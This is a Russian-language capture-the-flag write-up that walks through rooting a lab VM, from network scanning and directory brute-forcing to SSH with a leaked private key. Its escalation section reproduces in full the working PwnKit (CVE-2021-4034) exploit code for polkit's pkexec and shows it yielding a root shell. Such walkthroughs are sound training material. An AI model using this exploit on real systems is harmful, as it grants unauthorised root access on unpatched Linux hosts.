Цель - Найти флаг, получить права доступа пользователя root(сложность: Medium)

Сложность: средняя.

Решение:
1.Узнаём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.26

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.26 -oN pwnB0xCTF_nmap
```
```bash
  Nmap scan report for 10.0.2.26
  Host is up (0.00022s latency).
  Not shown: 65533 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.7 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 68:17:b7:f5:f1:c4:41:36:71:a4:81:cc:48:f2:06:2e (RSA)
  |   256 8a:09:93:c3:51:a4:57:27:e6:b0:4d:bb:06:c1:95:0c (ECDSA)
  |_  256 9f:31:d8:a5:d9:e2:61:38:12:a5:5e:1f:2b:a9:21:ec (ED25519)
  2000/tcp open  http    Apache httpd 2.4.18
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  | http-robots.txt: 1 disallowed entry 
  |_/d81e8213797f23651cf57e59b4bd8da0/
  |_http-title: \xD0\x9E\xD1\x88\xD0\xB8\xD0\xB1\xD0\xBA\xD0\xB0 404
  |_http-server-header: Apache/2.4.18 (Ubuntu)
  MAC Address: 08:00:27:58:F6:80 (Oracle VirtualBox virtual NIC)
  Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  # Nmap done at Wed Aug 12 09:51:05 2026 -- 1 IP address (1 host up) scanned in 9.90 seconds
```

3.Заходим на http://10.0.2.26:2000/:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/c0028406-20ca-4472-aae4-6ac3eaf6db2a" />

4.Пробуем пробрутить директории это домена:
```bash
  feroxbuster -u http://10.0.2.26:2000/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.26:2000/
   🚩  In-Scope Url          │ 10.0.2.26
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       31w      273c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       28w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  404      GET        9l       31w      273c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       28w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       48l      108w     1172c http://10.0.2.26:2000/
  301      GET        9l       28w      340c http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0 => http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/
  301      GET        9l       28w      347c http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden => http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden/
  200      GET        1l        1w     2241c http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden/key
  [####################] - 27s    90006/90006   0s      found:4       errors:2771   
  [####################] - 26s    30000/30000   1133/s  http://10.0.2.26:2000/ 
  [####################] - 26s    30000/30000   1138/s  http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/ 
  [####################] - 26s    30000/30000   1152/s  http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden/
```

5.Нашли интересный последовательный путь по директории:
http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/ae14b371-ef59-4310-8f0c-96c22610e87a" />
Запомним AUTHOR: player - может пригодится
http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/528c1d1a-4a07-47b2-a252-eaf8f62a336d" />
http://10.0.2.26:2000/d81e8213797f23651cf57e59b4bd8da0/hidden/key
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/3d672d4d-33fd-4747-8059-621e3b43aa48" />
Ого, нашли большой текст зашифрованный в base64. Дешифруем:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/d7a146f6-2912-442b-af2f-e927f9c201fb" />
Так это приватный SSH-ключ!

6.Пробуем, с помощью найденной информации,подключиться к системе по ssh
```bash
  ssh -i id_rsa player@10.0.2.26
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-142-generic i686)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
  194 packages can be updated.
  138 updates are security updates.
  
  
  Last login: Tue Sep 24 15:46:12 2024 from 192.168.11.55
  player@b0x:~$
```
Зашли! Поищем что-нибудь интересное:
```bash
  player@b0x:~$ ls
  hint.txt  key  key.pub
  player@b0x:~$ cat hint.txt
  CVE-2021-4034??
```

7.Это огромнейшая подсказка! Пробуем найти этот CVE в exploit-db:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/ddfc55f4-515c-403d-be1c-7c8d96a6f0d0" />

```
  # Exploit Title: PolicyKit-1 0.105-31 - Privilege Escalation
  # Exploit Author: Lance Biggerstaff
  # Original Author: ryaagard (https://github.com/ryaagard)
  # Date: 27-01-2022
  # Github Repo: https://github.com/ryaagard/CVE-2021-4034
  # References: https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
  
  # Description: The exploit consists of three files `Makefile`, `evil-so.c` & `exploit.c`
  
  ##### Makefile #####
  
  all:
  	gcc -shared -o evil.so -fPIC evil-so.c
  	gcc exploit.c -o exploit
  
  clean:
  	rm -r ./GCONV_PATH=. && rm -r ./evildir && rm exploit && rm evil.so
  
  #################
  
  ##### evil-so.c #####
  
  #include <stdio.h>
  #include <stdlib.h>
  #include <unistd.h>
  
  void gconv() {}
  
  void gconv_init() {
      setuid(0);
      setgid(0);
      setgroups(0);
  
      execve("/bin/sh", NULL, NULL);
  }
  
  #################
  
  ##### exploit.c #####
  
  #include <stdio.h>
  #include <stdlib.h>
  
  #define BIN "/usr/bin/pkexec"
  #define DIR "evildir"
  #define EVILSO "evil"
  
  int main()
  {
      char *envp[] = {
          DIR,
          "PATH=GCONV_PATH=.",
          "SHELL=ryaagard",
          "CHARSET=ryaagard",
          NULL
      };
      char *argv[] = { NULL };
  
      system("mkdir GCONV_PATH=.");
      system("touch GCONV_PATH=./" DIR " && chmod 777 GCONV_PATH=./" DIR);
      system("mkdir " DIR);
      system("echo 'module\tINTERNAL\t\t\tryaagard//\t\t\t" EVILSO "\t\t\t2' > " DIR "/gconv-modules");
      system("cp " EVILSO ".so " DIR);
  
      execve(BIN, argv, envp);
  
      return 0;
  }
  
  #################
```
Нашли!(Оговорка: тут нужно создать 3 файла на системе жертвы, но Makefile можно и не делать, так как я пробовал это проэксплуатировать через ```bash make```, но не получилось. Так что можно прокомпилировать всё в ручную без Makefile). Проэксплуатируем:
```bash
  player@b0x:~$ mkdir /tmp/exploit
  player@b0x:~$ cd /tmp/exploit
  player@b0x:/tmp/exploit$ cat > evil-so.c << 'EOF'
  > #include <stdio.h>
  > #include <stdlib.h>
  > #include <unistd.h>
  > 
  > void gconv() {}
  > 
  > void gconv_init() {
  >     setuid(0);
  >     setgid(0);
  >     setgroups(0);
  >     
  >     // Для CTF часто лучше использовать /bin/bash
  >     execve("/bin/sh", NULL, NULL);
  > }
  > EOF
  player@b0x:/tmp/exploit$ cat > exploit.c << 'EOF'
  > #include <stdio.h>
  > #include <stdlib.h>
  > 
  > #define BIN "/usr/bin/pkexec"
  > #define DIR "evildir"
  > #define EVILSO "evil"
  > 
  > int main()
  > {
  >     char *envp[] = {
  >         DIR,
  >         "PATH=GCONV_PATH=.",
  >         "SHELL=ryaagard",
  >         "CHARSET=ryaagard",
  >         NULL
  >     };
  >     char *argv[] = { NULL };
  > 
  >     system("mkdir GCONV_PATH=.");
  >     system("touch GCONV_PATH=./" DIR " && chmod 777 GCONV_PATH=./" DIR);
  >     system("mkdir " DIR);
  >     system("echo 'module\tINTERNAL\t\t\tryaagard//\t\t\t" EVILSO "\t\t\t2' > " DIR "/gconv-modules");
  >     system("cp " EVILSO ".so " DIR);
  > 
  >     execve(BIN, argv, envp);
  > 
  >     return 0;
  > }
  > EOF
  player@b0x:/tmp/exploit$ gcc -shared -o evil.so -fPIC evil-so.c
  evil-so.c: In function ‘gconv_init’:
  evil-so.c:10:5: warning: implicit declaration of function ‘setgroups’ [-Wimplicit-function-declaration]
       setgroups(0);
       ^
  evil-so.c:13:5: warning: null argument where non-null required (argument 2) [-Wnonnull]
       execve("/bin/sh", NULL, NULL);
       ^
  player@b0x:/tmp/exploit$ ^C
  player@b0x:/tmp/exploit$ gcc exploit.c -o exploit
  exploit.c: In function ‘main’:
  exploit.c:25:5: warning: implicit declaration of function ‘execve’ [-Wimplicit-function-declaration]
       execve(BIN, argv, envp);
       ^
  player@b0x:/tmp/exploit$ ./exploit
  # id
  uid=0(root) gid=0(root) groups=0(root)
  # whoami
  root
```
Эксплуатация прошла успешно
```bash
  # cd /root       
  # sudo -l
  Matching Defaults entries for root on b0x:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User root may run the following commands on b0x:
      (ALL : ALL) ALL
  # ls            
  root.txt
  # cat root.txt
  
  ██████╗ ██╗    ██╗███╗   ██╗                      
  ██╔══██╗██║    ██║████╗  ██║                      
  ██████╔╝██║ █╗ ██║██╔██╗ ██║  CTF{R00T!R00T!}                    
  ██╔═══╝ ██║███╗██║██║╚██╗██║                      
  ██║     ╚███╔███╔╝██║ ╚████║                      
  ╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝                      
                                                    
  ██████╗  ██████╗ ██╗  ██╗ ██████╗████████╗███████╗
  ██╔══██╗██╔═████╗╚██╗██╔╝██╔════╝╚══██╔══╝██╔════╝
  ██████╔╝██║██╔██║ ╚███╔╝ ██║        ██║   █████╗  
  ██╔══██╗████╔╝██║ ██╔██╗ ██║        ██║   ██╔══╝  
  ██████╔╝╚██████╔╝██╔╝ ██╗╚██████╗   ██║   ██║     
  ╚═════╝  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝   ╚═╝   ╚═╝
```
Получили права доступа пользователя root и нашли флаг)
